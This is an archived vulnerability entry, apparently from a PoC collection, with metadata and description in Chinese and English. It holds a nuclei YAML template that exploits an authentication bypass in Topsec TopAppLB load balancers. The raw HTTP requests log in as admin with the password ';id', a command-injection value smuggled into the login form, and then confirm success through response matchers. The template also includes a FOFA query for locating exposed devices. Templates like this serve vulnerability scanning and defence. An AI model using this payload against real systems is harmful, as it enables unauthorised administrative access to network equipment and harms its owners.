---
title: 'topsec-topapplb-auth-bypass: Topsec TopAppLB - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: 天融信
product: Topsec TopAppLB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/topsec/topsec-topapplb-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/2dGFy0QCxY02H_iP3VKyJubsg0xO0k89Mvd3aGfXw9oMe-7KsEEL-vBP2Rp2AsKKkEQP0WCThIZxuMTcRsnC7kLGA139wE5FNLGkW8gkQSNhZg
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/topsec/topsec-topapplb-auth-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/topsec/topsec-topapplb-auth-bypass.yaml
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# topsec-topapplb-auth-bypass: Topsec TopAppLB - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2dGFy0QCxY02H_iP3VKyJubsg0xO0k89Mvd3aGfXw9oMe-7KsEEL-vBP2Rp2AsKKkEQP0WCThIZxuMTcRsnC7kLGA139wE5FNLGkW8gkQSNhZg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Topsec TopAppLB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Topsec TopAppLB is vulnerable to authetication bypass .Enter any account on the login page, the password is `;id`.

## PoC

```yaml
id: topsec-topapplb-auth-bypass

info:
  name: Topsec TopAppLB - Authentication Bypass
  author: SleepingBag945
  severity: high
  description: |
    Topsec TopAppLB is vulnerable to authetication bypass .Enter any account on the login page, the password is `;id`.
  reference:
    - https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Topsec-TopAppLB-Any-account-Login.json
  metadata:
    verified: true
    max-request: 2
    fofa-query: title="TopApp-LB 负载均衡系统"
  tags: topsec,topapplb,auth-bypass,vuln

http:
  - raw:
      - |
        POST /login_check.php  HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        userName=admin&password=%3Bid
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 302 && status_code_2 == 200'
          - 'contains(body_2,"var IsHeadMin ")'
          - 'contains(header_1,"redirect.php") && !contains(tolower(header_1), "error=1")'
        condition: and
# digest: 490a00463044022001365cc58d849b2dcd69d94bc35eb5197ded53b5bce3e137837022b7cc9512bf02203a5a0f7497a1e560c6cf59bf5f8d5dcb12080d0781b1d1142f9b24a38c458704:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_topsec-topapplb-auth-bypass-topsec-topapplb-authentication-bypass.yaml`](../../pocs/2025/2025_topsec-topapplb-auth-bypass-topsec-topapplb-authentication-bypass.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/topsec/topsec-topapplb-auth-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/topsec/topsec-topapplb-auth-bypass.yaml
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
